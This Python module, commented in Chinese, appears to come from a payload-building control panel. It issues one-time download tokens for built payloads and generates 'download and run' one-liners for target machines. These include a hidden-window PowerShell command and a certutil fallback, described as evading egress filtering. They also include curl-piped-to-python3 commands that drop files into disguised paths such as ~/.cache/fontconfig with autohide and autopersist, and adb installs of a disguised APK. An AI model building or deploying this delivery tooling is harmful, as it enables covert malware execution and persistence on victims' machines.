# -*- coding: utf-8 -*-
"""一次性下载票据（/dl/<token>）、一行命令生成与产物延迟删除。

从 api.py 的 OperatorAPI 拆出的 ShareMixin；方法依赖 self.cfg / self._share /
self._share_lock / self._pending_del / self._pending_lock（在 OperatorAPI.__init__
里初始化）。
"""
import os
import threading
import time

from .common import _int, _local_ips


class ShareMixin:
    def make_share(self, fp, ttl=600, uses=3):
        """为 fp 生成一次性下载票据，返回 (token, 过期秒数)。

        关键：票据指向的是 `shares/` 目录下的独立副本，不是 payloads
        里的原件。原因是两条产品行为会直接撞车：

          * 控制台「生成后自动下载并删除服务器副本」默认勾选，下载成功后
            会调 `?delete=1&grace=0` 立刻 unlink 原件；
          * 一行命令链接（`/dl/<token>`）指向的正是这个原件。

        结果是：操作员看到界面上的「一行命令」，复制去目标机执行时
        文件已经被删了，返回 404，而且这个 404 看起来像「链接过期」。
        极难联想到是「自动删副本」把它删掉了。实测复现。

        副本放在 payloads 同级的 shares/ 下，与原件生命周期解耦：
        原件随时可删，票据仍然有效到 TTL 用尽。过期后由 _purge_shares
        统一清理，不在 payloads 列表里出现（那个目录只列 payloads/）。
        """
        import secrets
        import shutil
        tok = secrets.token_urlsafe(18)
        name = os.path.basename(fp)
        dst = fp
        try:
            sdir = os.path.join(os.path.dirname(self.cfg.path), "shares")
            os.makedirs(sdir, exist_ok=True)
            # 副本名带票据前缀，不能直接用 name。
            #
            # 用 name 会让同名产物互相覆盖：第一张票据还没过期，它指向的
            # 文件已被第二张票据的副本换成别的内容，目标机拉到与票据不对应
            # 的载荷，sha256 与体积全对不上。
            # 加 tok[:10] 前缀后每张票据各一份，孤儿副本由 _purge_share_files
            # 按「不再被引用」回收。
            cand = os.path.join(sdir, "%s_%s" % (tok[:10], name))
            # 用 copyfile 而不是 copy2：copy2 会带上原件 mtime，原件可能是一
            # 小时前构建的，副本一落地就看起来很老，_purge_share_files 的
            # 300 秒宽限期形同虚设，合法的一次下载会变 404。
            # 副本的 mtime 必须是签发票据的这一刻。
            shutil.copyfile(fp, cand)
            os.utime(cand, None)
            dst = cand
        except Exception:
            # 复制失败（磁盘满 / 权限）时退回原件，功能降级但不能报错。
            # 否则整个构建接口都会因为签名失败而 500。
            dst = fp
        with self._share_lock:
            # 顺手清掉已过期的，避免长期运行后字典无限膨胀
            now = time.time()
            for k in [k for k, v in self._share.items() if v["exp"] <= now]:
                self._share.pop(k, None)
            self._share[tok] = {"fp": dst, "exp": now + ttl,
                                "left": uses, "name": name}
        # 在锁外调用：_purge_share_files 自己要拿同一把锁，
        # threading.Lock 不可重入，放在 with 里会直接死锁。
        self._purge_share_files()
        return tok, ttl

    def _purge_share_files(self):
        """清掉 shares/ 里不再被任何票据引用的副本。

        票据用尽/过期后，字典里的条目没了，但磁盘副本还在，长期运行
        会在 shares/ 堆一堆孤儿文件。这里按「当前有效票据引用的路径集合」
        做差集清理，只在 make_share 时顺手跑一次。

        注意 take_share 里不要调用本函数：它被调用时 dispatch 还没
        开始读文件，任何在此刻发生的删除都会把一次合法下载变成 404。
        """
        try:
            sdir = os.path.join(os.path.dirname(self.cfg.path), "shares")
            if not os.path.isdir(sdir):
                return
            with self._share_lock:
                live = {os.path.abspath(v["fp"]) for v in self._share.values()}
            now = time.time()
            for n in os.listdir(sdir):
                p = os.path.abspath(os.path.join(sdir, n))
                if p in live:
                    continue
                try:
                    # 再给 5 分钟宽限：可能有请求正读到一半
                    if now - os.path.getmtime(p) > 300:
                        os.remove(p)
                except OSError:
                    pass
        except Exception:
            pass

    def take_share(self, tok, consume=True):
        """核销一次票据，返回 (磁盘路径, 原始文件名)；无效/过期/用尽返回 (None, "")。

        consume=False 用于 HEAD 探测：只验证不扣次数。否则 `curl -I`
        或者某些下载器/杀软的「先探一下」会把一次机会白吃掉，目标机上
        真正去拉时就是 404。
        """
        with self._share_lock:
            it = self._share.get(tok)
            if not it:
                return None, ""
            if it["exp"] <= time.time() or it["left"] <= 0:
                return None, ""
            # 先确认文件还在，再扣次数。
            # 反过来的话（先扣再查），文件已被回收时会白白烧掉一次机会，
            # 3 次用尽的票据可能连一次都没真正下载成功。
            if not os.path.isfile(it["fp"]):
                return None, ""
            if consume:
                it["left"] -= 1
            # 用尽后不立刻摘条目，只靠 left<=0 挡住后续请求。
            #
            # 本函数返回路径后 dispatch 才去 open(fp) 读字节。若这里把条目
            # 从字典删掉，另一个线程在 make_share 里算出的有效票据引用集合
            # 里就没有这个文件，一次合法下载会被判成孤儿删掉。
            # 条目保留到 exp 到期，过期清理统一在 make_share 里做。
            return it["fp"], it.get("name") or os.path.basename(it["fp"])

    # --------------------------------------------------- 一行命令生成 ----
    def _public_base(self):
        """推断目标机视角下可访问的基地址。

        优先用配置里的 public_host（有 CDN / 反代时必须显式配），
        否则取本机首个非回环 IPv4。不能用 127.0.0.1，一行命令是在
        目标机上执行的，127.0.0.1 指的是目标机自己。
        """
        host = (self.cfg.get("public_host") or "").strip()
        if not host:
            for ip in _local_ips():
                if not ip.startswith("127.") and not ip.startswith("169.254."):
                    host = ip
                    break
        if not host:
            host = "127.0.0.1"
        return "http://%s:%d" % (host, _int(self.cfg.get("api_port"), 5000, 1, 65535))

    def _attach_oneliner(self, h, result, kind, ttl=600, uses=3):
        """给构建结果补上「一行下载即运行」的命令与链接。

        kind: "windows" | "linux" | "android"
        返回本次写入的字段字典（同时就地写进 result）。
        """
        fp = result.get("path") or ""
        if not fp or not os.path.isfile(fp):
            return {}
        name = os.path.basename(fp)
        # 按真实后缀校正 kind。调用方传的 kind 按构建语言定，但一行命令
        # 必须匹配后缀才能跑起来：Linux 轨的 .py 要 curl|python3，
        # Windows 的 .exe 要 powershell，.apk 要 adb install。
        low = name.lower()
        if low.endswith(".apk"):
            kind = "android"
        elif low.endswith(".exe") or low.endswith(".dll"):
            kind = "windows"
        tok, ttl = self.make_share(fp, ttl=ttl, uses=uses)
        url = "%s/dl/%s" % (self._public_base(), tok)
        result["download_url"] = url
        result["download_name"] = name
        result["share_ttl"] = ttl
        result["share_uses"] = uses

        if kind == "linux":
            # 三种形态都给，按目标机情况挑：
            #   1) 管道直跑：不留文件，stub 内部会自己落盘到 ~/.cache
            #   2) 落盘再跑：便于人工核对
            #   3) 无 python 时先装（debian/ubuntu）
            py = "python3"
            result["oneliner"] = "curl -fsSL %s | %s -" % (url, py)
            result["oneliner_save"] = (
                "curl -fsSL %s -o /tmp/.fcc.py && %s /tmp/.fcc.py" % (url, py))
            result["oneliner_install"] = (
                "curl -fsSL %s | %s -" % (url, py))
            result["note"] = ("管道形态下 stub 会自动把 zipapp 落到 "
                              "~/.cache/fontconfig/ 并用 execv 接管，"
                              "因此 autohide / autopersist 依然生效。")
        elif kind == "android":
            # Android 没有一行命令下载即运行：APK 必须经系统安装器落地。
            # 套 Windows 的 powershell 模板只会产出安卓上不存在的命令。
            # 这里给两条真实路径：已 root 走 adb / 终端 pm，
            # 未 root 走浏览器下载再点击安装。
            result["oneliner"] = "adb install -r %s" % url
            result["oneliner_save"] = (
                "curl -fsSL %s -o /tmp/.sys.apk && adb install -r /tmp/.sys.apk"
                % url)
            result["note"] = ("Android 无法管道执行，必须安装。已 root 或有 "
                              "adb 的机器用 adb install；否则把链接发到目标机"
                              "浏览器打开并允许「安装未知来源应用」。")
        else:
            # Windows：powershell -w hidden 不弹窗；IWR 走系统代理与 TLS 栈，
            # 比 certutil 更不容易被出口设备按 UA 拦。下载到 %TEMP% 后
            # Start-Process 拉起，父进程立刻退出，不留 cmd 窗口。
            ps = ("powershell -nop -w hidden -c \""
                  "$u='%s';$p=Join-Path $env:TEMP '%s';"
                  "iwr -UseBasicParsing $u -OutFile $p;"
                  "Start-Process -FilePath $p\"" % (url, name))
            result["oneliner"] = ps
            # 备用：certutil 在部分受限 PowerShell 环境更稳（不走 IWR 的
            # 进度条与 TLS 版本协商），但会留一条 certutil 进程记录。
            result["oneliner_certutil"] = (
                "certutil -urlcache -split -f %s \"%%TEMP%%\\%s\" "
                "&& start \"\" \"%%TEMP%%\\%s\"" % (url, name, name))
            result["note"] = ("PowerShell 形态在 Win10/11 默认可用；"
                              "若目标禁用了 PowerShell，改用 certutil 备用行。")
        _keys = ("download_url", "download_name", "share_ttl", "share_uses",
                 "oneliner", "oneliner_save", "oneliner_install",
                 "oneliner_certutil", "oneliner_win", "note")
        return {k: result[k] for k in _keys if k in result}

    # ------------------------------------------------------- 产物延迟删除 --
    def _purge_file(self, fp):
        """宽限期到点后真正删盘。"""
        with self._pending_lock:
            self._pending_del.pop(fp, None)
        try:
            if os.path.isfile(fp):
                os.remove(fp)
        except OSError:
            pass

    def schedule_delete(self, fp, delay=120):
        """安排 fp 在 delay 秒后删除；重复调用会重置倒计时。

        delay<=0 表示立即删。
        """
        with self._pending_lock:
            old = self._pending_del.pop(fp, None)
            if old is not None:
                old.cancel()
            if delay <= 0:
                timer = None
            else:
                timer = threading.Timer(delay, self._purge_file, args=(fp,))
                # daemon：服务重启时不该被这些定时器挂住
                timer.daemon = True
                self._pending_del[fp] = timer
        if timer is not None:
            timer.start()
        else:
            self._purge_file(fp)

    def cancel_delete(self, fp):
        """取消待删（操作员改主意 / 又勾掉了自动删除）。"""
        with self._pending_lock:
            t = self._pending_del.pop(fp, None)
        if t is not None:
            t.cancel()

    def cancel_pending_for(self, name):
        """撤销某个载荷名下的全部待删任务（同名重建时用）。

        场景：先建 yj_a 勾了自动下载（排了 120 秒后删），紧接着又用同一个
        名字建一次，新产物覆盖了同一路径。旧定时器到点按路径 unlink。
        删掉的是新文件：操作员刚生成的载荷在服务器上凭空消失，
        而此时他可能还没下载完。定时器只认路径不认文件身份，
        所以只能在新构建落地时主动撤销。

        按扩展名逐个撤：同一个 name 在不同语言轨下产物扩展名不同
        （.exe / .py / .apk），而删除队列里的键是绝对路径。
        """
        pdir = os.path.join(os.path.dirname(self.cfg.path), "payloads")
        for ext in (".exe", ".py", ".apk", ".dll", ".bin", ""):
            self.cancel_delete(os.path.join(pdir, name + ext))
